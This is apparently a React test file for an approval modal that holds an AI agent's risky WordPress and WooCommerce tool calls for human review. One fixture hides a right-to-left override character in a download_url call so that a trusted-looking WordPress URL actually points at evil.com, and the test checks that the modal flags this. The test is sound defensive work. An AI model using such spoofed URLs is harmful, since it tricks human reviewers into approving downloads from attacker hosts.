/**
 * PermissionModal: an ordinary prompt keeps "Allow all"; a prompt held by the
 * backend's human-approval gate shows its plain-language summary, says when it
 * cannot be undone, offers NO "Allow all", focuses Deny, and approving echoes the
 * request through approvePermission (the context adds the one-time nonce).
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import '@testing-library/jest-dom/vitest';
import { act, cleanup, fireEvent, render, screen } from '@testing-library/react';

const chat = vi.hoisted(() => ({
  pendingPermission: null as unknown,
  approvePermission: vi.fn(),
  denyPermission: vi.fn(),
  setAutoAllowTools: vi.fn(),
}));
vi.mock('../../context/ChatContext', () => ({ useChat: () => chat }));

import { PermissionModal } from './PermissionModal';

const GATED = {
  requestId: 'r1',
  tool: 'mcp__gate__woo_create_refund',
  input: { order_id: 1042, amount: '59.00', api_refund: true },
  description: 'Refund 59.00 USD on order #1042 for Jane Doe. This cannot be undone.',
  gate: {
    nonce: 'n-1', headline: 'Refund 59.00 USD on order #1042 for Jane Doe', title: 'Refund an order', category: 'money', irreversible: true,
    lines: [{ label: 'Amount', value: '59.00 USD' }, { label: 'Customer', value: 'Jane Doe <j@x.test>' }],
  },
};

beforeEach(() => { Object.values(chat).forEach((v) => typeof v === 'function' && (v as ReturnType<typeof vi.fn>).mockReset?.()); });
afterEach(cleanup);

describe('PermissionModal', () => {
  it('ordinary prompt: raw input and Allow all are shown', () => {
    chat.pendingPermission = { requestId: 'r0', tool: 'mcp__x__do_thing', input: { a: 1 } };
    render(<PermissionModal />);
    expect(screen.getByText('Yes, allow all (Recommended)')).toBeInTheDocument();
    expect(screen.queryByTestId('gate-summary')).toBeNull();
  });

  it('gated prompt: human summary, irreversible warning, no Allow all, no raw JSON', () => {
    chat.pendingPermission = GATED;
    render(<PermissionModal />);
    expect(screen.getByTestId('gate-summary')).toHaveTextContent('Refund 59.00 USD on order #1042 for Jane Doe');
    expect(screen.getByTestId('gate-summary')).toHaveTextContent('Jane Doe <j@x.test>');
    expect(screen.getByTestId('gate-irreversible')).toHaveTextContent('This cannot be undone.');
    expect(screen.queryByText('Yes, allow all (Recommended)')).toBeNull();
    expect(document.querySelector('pre')).toBeNull();
  });

  it('gated prompt: Deny is focused, Allow approves once, Allow all can never be reached', () => {
    chat.pendingPermission = GATED;
    render(<PermissionModal />);
    expect(screen.getByText('Deny').closest('button')).toHaveFocus();
    fireEvent.click(screen.getByText('Yes, allow this once'));
    expect(chat.approvePermission).toHaveBeenCalledTimes(1);
    expect(chat.setAutoAllowTools).not.toHaveBeenCalled();
  });

  it('gated prompt: no per-tool allow buttons (a tool allow-list must not bypass the gate)', () => {
    chat.pendingPermission = GATED;
    render(<PermissionModal />);
    expect(screen.queryByText('Yes, allow this tool for this session')).toBeNull();
    expect(screen.queryByText('Yes, always allow this tool')).toBeNull();
  });

  it('gated prompt: Escape does not dismiss — the user must choose', () => {
    chat.pendingPermission = GATED;
    render(<PermissionModal />);
    fireEvent.keyDown(window, { key: 'Escape' });
    expect(chat.denyPermission).not.toHaveBeenCalled();
    expect(chat.approvePermission).not.toHaveBeenCalled();
  });

  const SNIPPET = {
    requestId: 'r2',
    tool: 'mcp__gate__run_snippet',
    input: { code: "require_once ABSPATH . 'wp-admin/includes/file.php';\n$api = plugins_api('plugin_information', array('slug' => 'elementor'));" },
    gate: {
      nonce: 'n-2', headline: 'Run PHP', title: 'Run PHP', category: 'code-exec', irreversible: false, argsHash: 'abc',
      lines: [
        { label: 'Reason', value: `${'Because the owner asked. '.repeat(20)} (assistant-provided)` },
        { label: 'Code', value: 'ignored when input has code' },
      ],
    },
  };

  it('says how many invisible characters were shown as <U+XXXX>, and flags the real host behind a bidi char', () => {
    chat.pendingPermission = {
      ...SNIPPET,
      input: { code: "download_url('https://downloads.wordpress.org‮@evil.com/p.zip');" },
    } as typeof SNIPPET;
    render(<PermissionModal />);
    expect(screen.getByTestId('gate-hidden-chars')).toHaveTextContent('1 invisible or control character');
    expect(screen.getByTestId('gate-code')).toHaveTextContent('<U+202E>');
    expect(screen.getByTestId('gate-detected')).toHaveTextContent('evil.com');
  });

  it('gated code prompt: wide stacked layout, derived summary, code block, labelled unverified reason', () => {
    chat.pendingPermission = SNIPPET;
    const { container } = render(<PermissionModal />);
    expect(container.querySelector('.ewb-perm-card--gate')).not.toBeNull();
    expect(container.querySelector('.ewb-perm-footer')).not.toBeNull();
    expect(container.querySelector('dl.ewb-perm-rows')).toBeNull(); // no two-column table
    expect(screen.getByTestId('gate-what')).toHaveTextContent('Run PHP');
    expect(screen.getByTestId('gate-detected')).toHaveTextContent('Detected in the code');
    expect(screen.getByTestId('gate-detected')).toHaveTextContent('installs a plugin: elementor');
    expect(screen.getByTestId('gate-code')).toHaveClass('ewb-perm-code');
    expect(screen.getByTestId('gate-code')).toHaveTextContent("plugins_api('plugin_information'");
    expect(screen.getByTestId('gate-reason')).toHaveTextContent('unverified');
    expect(screen.getByTestId('gate-reason')).not.toHaveTextContent('(assistant-provided)');
  });

  it('long reason is clamped and expands with Show more; gate stays Deny-focused', () => {
    chat.pendingPermission = SNIPPET;
    const { container } = render(<PermissionModal />);
    expect(container.querySelector('.ewb-perm-reason-text--clamped')).not.toBeNull();
    fireEvent.click(screen.getByText('Show more'));
    expect(container.querySelector('.ewb-perm-reason-text--clamped')).toBeNull();
    expect(screen.getByText('Deny').closest('button')).toHaveFocus();
    expect(screen.queryByText('Yes, allow all (Recommended)')).toBeNull();
  });

  it('a non-reason line whose value ends in (assistant-provided) is shown as a normal row, not clamped', () => {
    chat.pendingPermission = {
      requestId: 'r3', tool: 'mcp__gate__woo_create_refund', input: {},
      gate: { nonce: 'n-3', headline: 'Refund', title: 't', category: 'money', irreversible: true,
        lines: [{ label: 'Path', value: '/etc/real-arg (assistant-provided)' }] },
    };
    render(<PermissionModal />);
    expect(screen.queryByTestId('gate-reason')).toBeNull();
    expect(screen.getByTestId('gate-summary')).toHaveTextContent('/etc/real-arg (assistant-provided)');
  });

  it('input.content on a non-code tool is not rendered as Code to run', () => {
    chat.pendingPermission = {
      requestId: 'r4', tool: 'mcp__gate__wp_update_post', input: { post_id: 4, content: '<p>SECRET-BODY</p>' },
      gate: { nonce: 'n-4', headline: 'Update post 4', title: 't', category: 'content', irreversible: false, lines: [] },
    };
    render(<PermissionModal />);
    expect(screen.queryByTestId('gate-code')).toBeNull();
    expect(screen.getByTestId('gate-what')).toHaveTextContent('Update post 4');
  });

  it('expanded-reason and copied state do not carry over to the next prompt', () => {
    chat.pendingPermission = SNIPPET;
    const { rerender } = render(<PermissionModal />);
    fireEvent.click(screen.getByText('Show more'));
    expect(screen.getByText('Show less')).toBeInTheDocument();
    chat.pendingPermission = { ...SNIPPET, requestId: 'r5', gate: { ...SNIPPET.gate, nonce: 'n-5' } };
    rerender(<PermissionModal />);
    expect(screen.getByText('Show more')).toBeInTheDocument();
  });

  it('real-shaped wp_create_snippet gate: PHP in the Code block, Snippet name stays a visible row', () => {
    chat.pendingPermission = {
      requestId: 'r6', tool: 'mcp__gate__wp_create_snippet', input: { name: 'Header tweak', code: "update_option('blogname','REALPHP');" },
      gate: { nonce: 'n-6', headline: 'Save PHP that can change the site', title: 't', category: 'code-exec', irreversible: false,
        lines: [
          { label: 'Why you are asked', value: 'changes options' },
          { label: 'Snippet', value: '\u201cHeader tweak\u201d (assistant-provided)' },
          { label: 'Purpose (as described by the assistant)', value: 'tidy (assistant-provided)' },
          { label: 'Code', value: "update_option('blogname','REALPHP');" },
        ] },
    };
    render(<PermissionModal />);
    expect(screen.getByTestId('gate-code')).toHaveTextContent('REALPHP');
    expect(screen.getByTestId('gate-code')).not.toHaveTextContent('Header tweak');
    expect(screen.getByTestId('gate-summary')).toHaveTextContent('Header tweak');
    expect(screen.queryByTestId('gate-reason')).toBeNull();
  });

  it('Copied reverts to Copy after a moment, within the same prompt', async () => {
    vi.useFakeTimers();
    Object.assign(navigator, { clipboard: { writeText: vi.fn().mockResolvedValue(undefined) } });
    chat.pendingPermission = SNIPPET;
    render(<PermissionModal />);
    await act(async () => { fireEvent.click(screen.getByLabelText('Copy')); });
    expect(screen.getByLabelText('Copy')).toHaveTextContent('Copied');
    await act(async () => { vi.advanceTimersByTime(2500); });
    expect(screen.getByLabelText('Copy')).not.toHaveTextContent('Copied');
    vi.useRealTimers();
  });

  it('woo coupon gate: the Code line stays a row, no Code to run block, no Copy', () => {
    chat.pendingPermission = {
      requestId: 'r7', tool: 'mcp__gate__woo_create_coupon', input: { code: 'SAVE20', amount: '20' },
      gate: { nonce: 'n-7', headline: 'Create coupon SAVE20', title: 't', category: 'money', irreversible: false,
        lines: [{ label: 'Code', value: 'SAVE20' }, { label: 'Discount', value: '20' }] },
    };
    render(<PermissionModal />);
    expect(screen.queryByTestId('gate-code')).toBeNull();
    expect(screen.queryByLabelText('Copy')).toBeNull();
    expect(screen.getByTestId('gate-what')).toHaveAttribute('data-kind', 'generic');
    expect(screen.getByTestId('gate-summary')).toHaveTextContent('SAVE20');
    expect(screen.getByText('Code')).toBeInTheDocument();
  });

  it('replace_in_snippet_code: block is labelled as the changed part only', () => {
    chat.pendingPermission = {
      requestId: 'r8', tool: 'mcp__gate__replace_in_snippet_code', input: { id: 3, search: 'old();', replace: 'newfn();' },
      gate: { nonce: 'n-8', headline: 'Change PHP that runs on the site', title: 't', category: 'code-exec', irreversible: false,
        lines: [{ label: 'Code', value: 'newfn();' }] },
    };
    render(<PermissionModal />);
    expect(screen.getByTestId('gate-code')).toHaveTextContent('newfn();');
    expect(screen.getByText('Replacement code (changed part only)')).toBeInTheDocument();
    expect(screen.queryByText('Code to run')).toBeNull();
  });
  it('gated prompt with a very large code input still renders its prompt, without a raw JSON dump', () => {
    const code = "wp_mail('a@b.c','s','m');\n" + '// pad pad pad pad pad pad pad\n'.repeat(15000);
    chat.pendingPermission = {
      requestId: 'r-big', tool: 'mcp__gate__run_snippet_once', input: { code, description: 'x' },
      gate: { nonce: 'n-big', headline: 'Run PHP that sends email', title: 'Run PHP', category: 'code-exec', irreversible: false, lines: [{ label: 'Large input', value: 'Only part of this input is shown here.' }] },
    };
    const stringify = vi.spyOn(JSON, 'stringify');
    render(<PermissionModal />);
    expect(screen.getByText('Deny')).toBeInTheDocument();
    expect(screen.getByText('Yes, allow this once')).toBeInTheDocument();
    expect(screen.getByTestId('gate-summary')).toHaveTextContent('Run PHP that sends email');
    expect(stringify.mock.calls.some(([v]) => typeof v === 'object' && v !== null && (v as { code?: string }).code === code)).toBe(false);
    stringify.mockRestore();
  });

  it('an elided gated prompt offers no Copy (it would copy partial code) and says the input is partial', () => {
    chat.pendingPermission = {
      requestId: 'r-el', tool: 'mcp__gate__run_snippet_once', input: { code: "wp_mail('a@b.c','s','m');" },
      inputTruncated: true,
      gate: { nonce: 'n-el', headline: 'Run PHP that sends email', title: 'Run PHP', category: 'code-exec', irreversible: false, lines: [] },
    };
    render(<PermissionModal />);
    expect(screen.queryByText('Copy')).toBeNull();
    expect(screen.getByTestId('gate-truncated')).toBeInTheDocument();
  });

  it('a whole gated prompt still offers Copy and no truncation banner', () => {
    chat.pendingPermission = {
      requestId: 'r-ok', tool: 'mcp__gate__run_snippet_once', input: { code: "wp_mail('a@b.c','s','m');" },
      gate: { nonce: 'n-ok', headline: 'Run PHP that sends email', title: 'Run PHP', category: 'code-exec', irreversible: false, lines: [] },
    };
    render(<PermissionModal />);
    expect(screen.getByText('Copy')).toBeInTheDocument();
    expect(screen.queryByTestId('gate-truncated')).toBeNull();
  });

  it('an elided UNGATED prompt shows the truncation banner', () => {
    chat.pendingPermission = { requestId: 'r-ug', tool: 'mcp__x__do_thing', input: { a: 'x' }, inputTruncated: true };
    render(<PermissionModal />);
    expect(screen.getByTestId('perm-truncated')).toBeInTheDocument();
  });

  it('an input_too_large refusal says so, shows no input and offers only Dismiss', () => {
    chat.pendingPermission = { requestId: 'r-tl', tool: 'mcp__gate__run_snippet_once', input: {}, refusal: 'input_too_large' };
    render(<PermissionModal />);
    expect(screen.getByTestId('perm-too-large')).toHaveTextContent('too large to review');
    expect(screen.queryByText('Allow')).toBeNull();
    expect(screen.queryByText('Yes, allow all (Recommended)')).toBeNull();
    fireEvent.click(screen.getByText('Dismiss'));
    expect(chat.denyPermission).toHaveBeenCalledTimes(1);
  });
});
